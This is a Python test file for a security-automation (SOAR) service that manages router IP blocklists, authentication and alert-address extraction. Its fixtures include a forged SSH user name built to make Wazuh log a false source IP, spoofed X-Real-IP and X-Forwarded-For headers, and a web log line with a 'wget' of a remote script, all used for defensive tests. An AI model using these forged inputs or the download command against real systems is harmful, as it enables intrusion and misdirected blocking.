    device_id = lab.add_device(name="gateway", skill="mikrotik", address="192.0.2.6", list_token_hash=devices.hash_token(TOKEN))
    lab.tick()
    return device_id


def read_list(db, token=TOKEN, client_ip="192.0.2.6"):
    return actions.block_list(db, token=token, client_ip=client_ip)


def test_a_router_gets_only_its_own_actions_in_force(lab, db, router):
    assert read_list(db) == {"count": 0, "entries": []}
    ask(db)  # on another device
    ask(db, device_id=router)
    lab.tick()
    approve(db, 2)
    assert read_list(db)["count"] == 0  # approved, not checked again yet
    lab.fakes["gateway"].obeys = False  # a router acts by itself, later
    lab.tick()
    assert lab.action(2)["state"] == "APPLYING"
    listed = read_list(db)["entries"]
    assert [entry["address"] for entry in listed] == [HOSTILE] and 3590 <= listed[0]["seconds"] <= 3600

    lab.fakes["gateway"].blocked.add(HOSTILE)
    lab.tick(seconds=20)
    assert lab.action(2)["state"] == "ACTIVE"
    lab.now += timedelta(minutes=61)  # the executor is not running
    assert read_list(db)["count"] == 0


def test_a_removed_action_leaves_the_list_at_once(lab, db, router):
    read_list(db)
    ask(db, device_id=router)
    lab.tick()
    approve(db)
    lab.tick()
    assert read_list(db)["count"] == 1
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    assert read_list(db)["count"] == 0


def test_the_end_is_not_checked_while_the_router_can_still_add_the_address(lab, db, router):
    read_list(db)
    ask(db, device_id=router)
    lab.tick()
    approve(db)
    lab.fakes["gateway"].obeys = False
    lab.tick()
    actions.remove_action(db, action_id=1, current_user=ADMIN)
    lab.tick(seconds=2)
    assert lab.action()["state"] == "ENDING"
    lab.tick(seconds=15)
    assert lab.action()["state"] == "ENDED"


def test_a_router_ends_its_blocks_without_the_database_and_without_the_soc(lab, db, router, monkeypatch):
    read_list(db)
    ask(db, device_id=router)
    lab.tick()
    approve(db)
    lab.tick()
    assert lab.action()["state"] == "ACTIVE"
    monkeypatch.setattr(lab.executor, "_sessions", no_database)
    lab.tick(minutes=61)
    assert not lab.opened


def test_the_setup_in_place_works_until_the_new_one_is_used(lab, db, router):
    device = db.get(SoarDevice, router)
    device.new_list_token_hash = devices.hash_token("n" * 43)
    db.commit()
    refused(403, actions.block_list, db, token="n" * 43, client_ip="192.0.2.77")
    assert read_list(db)["count"] == read_list(db, token="n" * 43)["count"] == 0
    refused(401, read_list, db)


def test_a_setup_carries_a_new_token_and_leaves_the_old_one(lab, db, router, monkeypatch):
    monkeypatch.setattr(devices, "scanner_address", lambda targets: "192.0.2.10")
    monkeypatch.setattr(devices, "_served_certificate", lambda url: "-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----")
    script = devices.create_setup(db, device_id=router, current_user=ADMIN)["script"]
    token = re.search(r"Bearer ([\w-]{43})", script)[1]
    assert read_list(db)["count"] == 0
    assert read_list(db, token=token)["count"] == 0
    refused(401, read_list, db)


@pytest.mark.parametrize(
    "url", ["http://soc.example/api", "https://soc.example/a b", "https://soc.example:99999/api", "soc.example"]
)
def test_a_wrong_public_address_is_explained(lab, db, router, monkeypatch, url):
    monkeypatch.setattr(devices, "scanner_address", lambda targets: "192.0.2.10")
    monkeypatch.setenv("SOAR_PUBLIC_URL", url)
    assert "SOAR_PUBLIC_URL" in refused(409, devices.create_setup, db, device_id=router, current_user=ADMIN)


def test_a_router_that_does_not_read_the_list_fails_the_dry_run(lab, db, router):
    ask(db, device_id=router)
    lab.tick()
    assert "never downloaded" in lab.action()["dry_run"]["problems"][0]
    read_list(db)
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick()
    assert lab.action()["dry_run"]["ok"]
    actions.repeat_dry_run(db, action_id=1, current_user=ANALYST)
    lab.tick(minutes=4)
    assert "stopped downloading" in lab.action()["dry_run"]["problems"][0]


def test_the_list_needs_the_token_and_the_address_of_the_router(lab, db, router):
    refused(401, read_list, db, token="wrong")
    refused(401, read_list, db, token=None)
    refused(403, read_list, db, client_ip="192.0.2.77")
    assert read_list(db, client_ip="198.51.100.1")["count"] == 0  # another address of the same router


def test_the_route_of_the_list_trusts_the_address_seen_by_nginx(lab, db, router, monkeypatch):
    assert "/soar/blocklist" in PUBLIC_AUTH_PATHS
    monkeypatch.setattr(routers.soar, "SessionLocal", lab.sessions)
    bearer = {"Authorization": f"Bearer {TOKEN}"}
    client = TestClient(app, client=("127.0.0.1", 50000))
    assert client.get("/soar/blocklist", headers={**bearer, "X-Real-IP": "192.0.2.6"}).json() == {"count": 0, "entries": []}
    spoofed = {**bearer, "X-Real-IP": "192.0.2.77", "X-Forwarded-For": "192.0.2.6, 192.0.2.77"}
    assert client.get("/soar/blocklist", headers=spoofed).status_code == 403
    answer = client.get("/soar/blocklist", headers={"X-Real-IP": "192.0.2.6"})
    assert answer.status_code == 401 and answer.headers["www-authenticate"] == "Bearer"
    outside = TestClient(app, client=("192.0.2.77", 50000))
    assert outside.get("/soar/blocklist", headers={**bearer, "X-Real-IP": "192.0.2.6"}).status_code == 403


# --- addresses to choose from, access, summary ---------------------------------------------------------


def test_addresses_come_from_the_fields_of_the_alert_only(lab, db):
    alert = {
        "agent": {"name": "web", "ip": "192.168.50.99"},
        "data": {"srcip": HOSTILE, "dstip": "198.51.100.80"},
        "full_log": "please block 198.51.100.66 now",
    }
    db.add(Incident(id=9, status="NEW", raw_alert=json.dumps(alert), ai_analysis="Block 198.51.100.67"))
    db.add(ExposureAsset(ip="198.51.100.80", hostname="shop"))
    db.commit()
    items = {item["address"]: item for item in actions.incident_addresses(db, 9)["items"]}
    assert set(items) == {HOSTILE, "198.51.100.80", "192.168.50.99"}
    assert items[HOSTILE]["role"] == "Source" and items[HOSTILE]["obstacle"] is None
    assert items["198.51.100.80"]["name"] == "shop"
    assert "protected" in items["192.168.50.99"]["obstacle"]


def login(user, address):
    return f"Dec 31 04:00:00 web sshd[9]: Failed password for invalid user {user} from {address} port 4711 ssh2"


# The user name that makes Wazuh 4.14 read 198.51.100.9 as the source.
FORGED = "x from 198.51.100.9 port 22 ssh2"


@pytest.mark.parametrize(
    "fields, line, real",
    [
        ({"srcip": HOSTILE}, login("bob", HOSTILE), None),
        ({"srcip": "198.51.100.9"}, login(FORGED, HOSTILE), HOSTILE),
        ({"srcip": "198.51.100.9"}, login(FORGED, "2001:db8::5"), "2001:db8::5"),
        # Their own address in another field does not hide it.
        ({"srcip": "198.51.100.9", "srcuser": HOSTILE}, login(f"{HOSTILE} from 198.51.100.9", HOSTILE), HOSTILE),
        ({"srcip": HOSTILE, "dstip": "192.0.2.80"}, f"12:30:01 01:02:03:04:05:06 {HOSTILE}:4711 > 192.0.2.80.", None),
        # From the host itself: one of its users, or a tunnel.
        ({"srcip": "198.51.100.9"}, login(FORGED, "127.0.0.1"), "127.0.0.1"),
        ({"srcip": "198.51.100.9"}, login(FORGED, "::1"), "::1"),
        ({"srcip": "198.51.100.9"}, login(FORGED, "192.0.2.5"), "192.0.2.5"),
        ({"srcip": f"::ffff:{HOSTILE}"}, f"{HOSTILE} [::ffff:{HOSTILE}] through 127.0.0.1 on 192.0.2.5, version 1.2.3.4.5", None),
        ({"srcip": HOSTILE}, f'{HOSTILE} - - "GET / HTTP/1.1" 404 "Mozilla/5.0 (X11) Chrome/130.0.0.0 Safari/537.36"', None),
        ({"srcip": HOSTILE}, f'{HOSTILE} - - "GET /?x=wget+http://198.51.100.9/b.sh HTTP/1.1" 404', "198.51.100.9"),
        ({"srcip": HOSTILE}, json.dumps({"src_ip": HOSTILE, "answer": "198.51.100.9"}), None),
    ],
)
def test_an_address_that_is_only_in_the_log_line_raises_a_doubt(fields, line, real):
    alert = json.dumps({"agent": {"ip": "192.0.2.5"}, "data": fields, "full_log": line})
    doubts = address_doubts(Incident(id=9, raw_alert=alert), fields["srcip"].removeprefix("::ffff:"))
    assert [text.split(". ")[0] for text in doubts] == ([f"The log line of incident #9 also has {real}"] if real else [])


def test_the_administrator_reads_that_an_address_can_be_false(lab, db):
    alert = {"data": {"srcip": "198.51.100.9"}, "full_log": login(FORGED, HOSTILE)}
    db.add(Incident(id=9, status="NEW", raw_alert=json.dumps(alert)))
    db.commit()
    ask(db, target="198.51.100.9", incident_id=9)
    ask(db, target=HOSTILE, incident_id=9)
    lab.tick()
    assert lab.action(1)["dry_run"]["ok"] and f"also has {HOSTILE}" in lab.action(1)["dry_run"]["warnings"][0]
    assert "is not in the fields of the alert" in lab.action(2)["dry_run"]["warnings"][0]


def test_text_in_the_place_of_an_address_is_left_out(lab, db):
    written = ["\ud800", "a\x00b", "reboot now", "fe80::1%\ud800", "2001:db8::5", HOSTILE]
    db.add(Incident(id=9, status="NEW", raw_alert=json.dumps({"data": {"srcip": written}})))
    db.commit()
    items = {item["address"]: item["obstacle"] for item in actions.incident_addresses(db, 9)["items"]}
    assert set(items) == {"fe80::1", "2001:db8::5", HOSTILE} and items[HOSTILE] is None
    assert "IPv6" in items["2001:db8::5"]


def test_what_the_database_cannot_store_is_refused_by_the_api():
    request = {"device_id": 1, "action": "block_ip", "target": HOSTILE, "minutes": 60}
    assert routers.soar.ActionPayload(**request, reason="two\nlines").reason == "two\nlines"
    with pytest.raises(ValidationError):
        routers.soar.ActionPayload(**request, reason="a\x00b")


def test_times_are_in_utc_whatever_the_database_returns():
    assert iso(datetime(2026, 1, 1, 12, tzinfo=timezone(timedelta(hours=2)))) == "2026-01-01T10:00:00+00:00"


def test_every_open_action_is_listed(lab, db):
    db.add_all(
        SoarAction(
            device_id=1, device_name="edge", skill="fortigate", action="block_ip", target=f"198.51.100.{n + 1}",
            minutes=60, reason="-", state="REQUESTED",
        )
        for n in range(60)
    )
    db.commit()
    assert len(actions.list_actions(db)["items"]) == 60


@pytest.mark.parametrize(
    "method, path, roles",
    [
        ("GET", "/soar/devices", "AN AD"),
        ("GET", "/soar/skills/mikrotik", "AN AD"),
        ("GET", "/soar/actions", "AN AD"),
        ("GET", "/soar/actions/1", "AN AD"),
        ("GET", "/soar/incidents/1/addresses", "AN AD"),
        ("POST", "/soar/actions", "AN AD"),
        ("POST", "/soar/lookups", "AN AD"),
        ("POST", "/soar/actions/1/dry-run", "AN AD"),
        ("POST", "/soar/devices/1/check", "AN AD"),
        ("POST", "/soar/actions/1/approve", "AD"),
        ("POST", "/soar/actions/1/reject", "AD"),
        ("POST", "/soar/actions/1/remove", "AD"),
        ("POST", "/soar/actions/1/close", "AD"),
        ("POST", "/soar/devices", "AD"),
        ("PATCH", "/soar/devices/1", "AD"),
        ("DELETE", "/soar/devices/1", "AD"),
        ("POST", "/soar/devices/1/identity", "AD"),
        ("POST", "/soar/devices/1/setup", "AD"),
    ],
)
def test_access(method, path, roles):
    allowed = {user["role"][:2] for user in (ADMIN, ANALYST, VIEWER) if is_request_authorized(method, path, user)}
    assert allowed == set(roles.split())


def test_the_badge_counts_what_an_administrator_has_to_look_at(lab, db):
    before = activity_summary(db, now=lab.now)
    assert before["attention_count"] == 0 and before["executor"]["status"] == "OK"
    ask(db)
    assert activity_summary(db, now=lab.now)["pending_approvals"] == 1
    silent = activity_summary(db, now=lab.now + timedelta(minutes=5))
    assert silent["executor"]["status"] == "SILENT" and silent["attention_count"] == 2


def test_without_devices_nobody_has_to_start_the_executor(lab, db):
    devices.delete_device(db, device_id=1, current_user=ADMIN)
    summary = activity_summary(db, now=lab.now + timedelta(days=1))
    assert summary["executor"] is None and summary["attention_count"] == 0
